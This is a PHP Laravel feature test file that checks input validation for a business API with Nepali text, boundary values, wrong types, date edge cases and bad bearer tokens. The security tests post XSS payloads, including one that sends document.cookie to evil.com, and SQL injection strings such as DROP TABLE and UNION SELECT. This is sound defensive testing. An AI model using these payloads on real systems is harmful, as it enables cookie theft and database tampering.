<?php

namespace Tests\Feature\Api;

use Tests\AutocareTestCase;

/**
 * ═══════════════════════════════════════════════════════════════
 * Input Validation Edge Cases & Security Tests
 * Tests: XSS, SQL injection, Unicode, boundary values,
 *        special characters, empty strings, wrong types
 * ═══════════════════════════════════════════════════════════════
 */
class InputValidationTest extends AutocareTestCase
{
    // ─── XSS PREVENTION ─────────────────────────────────────

    public function test_xss_script_tag_in_name(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => '<script>alert("XSS")</script>',
        ]);
        // API stores data as-is; XSS prevention is handled at the frontend/rendering layer
        $response->assertCreated();
    }

    public function test_xss_in_bill_client_name(): void
    {
        $response = $this->apiPost('/bills', [
            'customer_name' => '"><img src=x onerror=alert(1)>',
            'bill_date' => '2026-02-01',
            'items' => [['product_name' => 'Test', 'quantity' => 1, 'unit_price' => 100]],
        ]);
        $response->assertCreated();
    }

    public function test_xss_in_description_field(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Office',
            'description' => '<img src="x" onerror="fetch(\'https://evil.com?c=\'+document.cookie)">',
            'amount' => 1000,
            'expense_date' => '2026-02-01',
        ]);
        $response->assertCreated();
    }

    // ─── SQL INJECTION PREVENTION ────────────────────────────

    public function test_sql_injection_in_name(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => "'; DROP TABLE customers; --",
        ]);
        $response->assertCreated();
        // App should still work after this
        $list = $this->apiGet('/customers');
        $list->assertOk();
    }

    public function test_sql_injection_in_search(): void
    {
        $response = $this->apiGet('/bills?search=' . urlencode("' OR 1=1 --"));
        $response->assertOk();
    }

    public function test_sql_injection_in_quotation_client(): void
    {
        $response = $this->apiPost('/quotations', [
            'customer_name' => "1' UNION SELECT * FROM users --",
            'quotation_date' => '2026-02-01',
            'items' => [['product_name' => 'Test', 'quantity' => 1, 'unit_price' => 100]],
        ]);
        $response->assertCreated();
    }

    // ─── UNICODE & NEPALI TEXT ───────────────────────────────

    public function test_nepali_text_in_customer_name(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => 'राम बहादुर श्रेष्ठ',
            'address' => 'काठमाडौं महानगरपालिका-३',
        ]);
        $response->assertCreated();
    }

    public function test_nepali_text_in_expense_category(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'कार्यालय खर्च',
            'description' => 'कागज र कलम किन्ने',
            'amount' => 500,
            'expense_date' => '2026-02-01',
        ]);
        $response->assertCreated();
    }

    public function test_nepali_text_in_bill(): void
    {
        $response = $this->apiPost('/bills', [
            'customer_name' => 'नेपाल टेक प्रा.लि.',
            'customer_address' => 'पुतलीसडक, काठमाडौं',
            'bill_date' => '2026-02-01',
            'notes' => 'यो एक परीक्षण बिल हो',
            'items' => [
                ['product_name' => 'ल्यापटप कम्प्युटर', 'quantity' => 1, 'unit_price' => 85000],
            ],
        ]);
        $response->assertCreated();
    }

    public function test_mixed_unicode_and_ascii(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => 'Ram राम 123 !@#',
        ]);
        $response->assertCreated();
    }

    public function test_emoji_in_text_fields(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => 'Customer 🏢',
            'notes' => 'Important ⭐ client 💰',
        ]);
        $response->assertCreated();
    }

    // ─── BOUNDARY VALUES ─────────────────────────────────────

    public function test_max_length_name_191(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => str_repeat('A', 191), // exactly at DB varchar limit
        ]);
        $response->assertCreated();
    }

    public function test_exceeds_max_length_name(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => str_repeat('A', 192), // 1 over DB varchar limit
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['name']);
    }

    public function test_expense_amount_zero(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Test',
            'amount' => 0,
            'expense_date' => '2026-02-01',
        ]);
        // min:0 allows 0
        $response->assertCreated();
    }

    public function test_expense_very_large_amount(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Large',
            'amount' => 9999999999.99, // max for decimal(12,2)
            'expense_date' => '2026-02-01',
        ]);
        $response->assertCreated();
    }

    public function test_bill_with_max_items(): void
    {
        $items = [];
        for ($i = 1; $i <= 50; $i++) {
            $items[] = ['product_name' => "Item #{$i}", 'quantity' => 1, 'unit_price' => 100];
        }
        $response = $this->apiPost('/bills', [
            'customer_name' => 'Max Items Test',
            'bill_date' => '2026-02-01',
            'items' => $items,
        ]);
        $response->assertCreated();
    }

    public function test_emi_tenure_months_boundary_1(): void
    {
        $response = $this->apiPost('/emis', [
            'type' => 'given',
            'party_name' => 'Boundary Test',
            'principal_amount' => 10000,
            'interest_rate' => 10,
            'interest_type' => 'flat',
            'tenure_months' => 1, // minimum
            'start_date' => '2026-01-01',
        ]);
        $response->assertCreated();
    }

    public function test_emi_tenure_months_boundary_360(): void
    {
        $response = $this->apiPost('/emis', [
            'type' => 'given',
            'party_name' => 'Boundary Test 360',
            'principal_amount' => 10000,
            'interest_rate' => 10,
            'interest_type' => 'reducing',
            'tenure_months' => 360, // maximum
            'start_date' => '2026-01-01',
        ]);
        $response->assertCreated();
    }

    public function test_emi_tenure_months_over_360(): void
    {
        $response = $this->apiPost('/emis', [
            'type' => 'given',
            'party_name' => 'Over Limit',
            'principal_amount' => 10000,
            'interest_rate' => 10,
            'interest_type' => 'flat',
            'tenure_months' => 361,
            'start_date' => '2026-01-01',
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['tenure_months']);
    }

    // ─── WRONG DATA TYPES ────────────────────────────────────

    public function test_string_for_numeric_amount(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Type Test',
            'amount' => 'not-a-number',
            'expense_date' => '2026-02-01',
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['amount']);
    }

    public function test_string_for_quantity(): void
    {
        $response = $this->apiPost('/bills', [
            'customer_name' => 'Type Test',
            'bill_date' => '2026-02-01',
            'items' => [['product_name' => 'Test', 'quantity' => 'five', 'unit_price' => 100]],
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['items.0.quantity']);
    }

    public function test_boolean_for_string_field(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => true, // boolean instead of string
        ]);
        // Laravel might cast true → "1" which passes string validation
        $this->assertTrue(in_array($response->status(), [201, 422]));
    }

    public function test_array_for_string_field(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => ['this', 'is', 'array'],
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['name']);
    }

    public function test_object_for_string_field(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => ['key' => 'value'],
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['name']);
    }

    public function test_integer_for_date_field(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Date Test',
            'amount' => 1000,
            'expense_date' => 'not-a-date', // clearly invalid date
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['expense_date']);
    }

    // ─── EMPTY & NULL VALUES ─────────────────────────────────

    public function test_empty_string_for_required_field(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => '',
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['name']);
    }

    public function test_whitespace_only_for_required_field(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => '   ',
        ]);
        // Laravel trims strings by default, so this should fail
        $response->assertStatus(422)->assertJsonValidationErrors(['name']);
    }

    public function test_null_for_required_field(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => null,
            'amount' => null,
            'expense_date' => null,
        ]);
        $response->assertStatus(422);
    }

    public function test_completely_empty_body(): void
    {
        $response = $this->apiPost('/bills', []);
        $response->assertStatus(422);
    }

    // ─── SPECIAL CHARACTERS ──────────────────────────────────

    public function test_special_characters_in_name(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => 'O\'Brien & Co. "Ltd." <Test> (Nepal)',
        ]);
        $response->assertCreated();
    }

    public function test_newlines_in_text(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Test',
            'description' => "Line 1\nLine 2\nLine 3",
            'amount' => 1000,
            'expense_date' => '2026-02-01',
        ]);
        $response->assertCreated();
    }

    public function test_tabs_in_text(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => "Tab\tCategory",
            'amount' => 500,
            'expense_date' => '2026-02-01',
        ]);
        $response->assertCreated();
    }

    public function test_backslash_in_text(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => 'C:\\Users\\Test\\Company',
        ]);
        $response->assertCreated();
    }

    public function test_html_entities_in_text(): void
    {
        $response = $this->apiPost('/customers', [
            'name' => '&amp; &lt; &gt; &quot;',
            'notes' => '&#x27; &#x2F;',
        ]);
        $response->assertCreated();
    }

    // ─── DATE EDGE CASES ─────────────────────────────────────

    public function test_leap_year_date(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Leap',
            'amount' => 100,
            'expense_date' => '2028-02-29', // valid leap year
        ]);
        $response->assertCreated();
    }

    public function test_invalid_leap_year_date(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Bad Leap',
            'amount' => 100,
            'expense_date' => '2026-02-29', // 2026 is not a leap year
        ]);
        $response->assertStatus(422)->assertJsonValidationErrors(['expense_date']);
    }

    public function test_far_future_date(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Future',
            'amount' => 100,
            'expense_date' => '2099-12-31',
        ]);
        $response->assertCreated();
    }

    public function test_very_old_date(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Old',
            'amount' => 100,
            'expense_date' => '1900-01-01',
        ]);
        $response->assertCreated();
    }

    // ─── NUMERIC PRECISION ───────────────────────────────────

    public function test_decimal_precision_in_amount(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Precision',
            'amount' => 1234.56789,
            'expense_date' => '2026-02-01',
        ]);
        $response->assertCreated();
    }

    public function test_negative_zero(): void
    {
        $response = $this->apiPost('/expenses', [
            'category' => 'Neg Zero',
            'amount' => -0.0,
            'expense_date' => '2026-02-01',
        ]);
        $response->assertCreated();
    }

    // ─── CONCURRENT-LIKE EDGE CASES ──────────────────────────

    public function test_rapid_sequential_creates(): void
    {
        for ($i = 1; $i <= 5; $i++) {
            $response = $this->apiPost('/expenses', [
                'category' => "Rapid #{$i}",
                'amount' => $i * 100,
                'expense_date' => '2026-02-01',
            ]);
            $response->assertCreated();
        }

        $list = $this->apiGet('/expenses');
        $this->assertGreaterThanOrEqual(5, count($list->json('data.data') ?? $list->json('data') ?? []));
    }

    // ─── AUTH EDGE CASES ─────────────────────────────────────

    public function test_invalid_bearer_token(): void
    {
        $response = $this->withHeaders(['Authorization' => 'Bearer invalid-token-12345'])
            ->getJson('/api/bills');
        $response->assertStatus(401);
    }

    public function test_expired_format_token(): void
    {
        $response = $this->withHeaders(['Authorization' => 'Bearer '])
            ->getJson('/api/bills');
        $response->assertStatus(401);
    }

    public function test_no_bearer_prefix(): void
    {
        $response = $this->withHeaders(['Authorization' => 'some-token'])
            ->getJson('/api/bills');
        $response->assertStatus(401);
    }
}
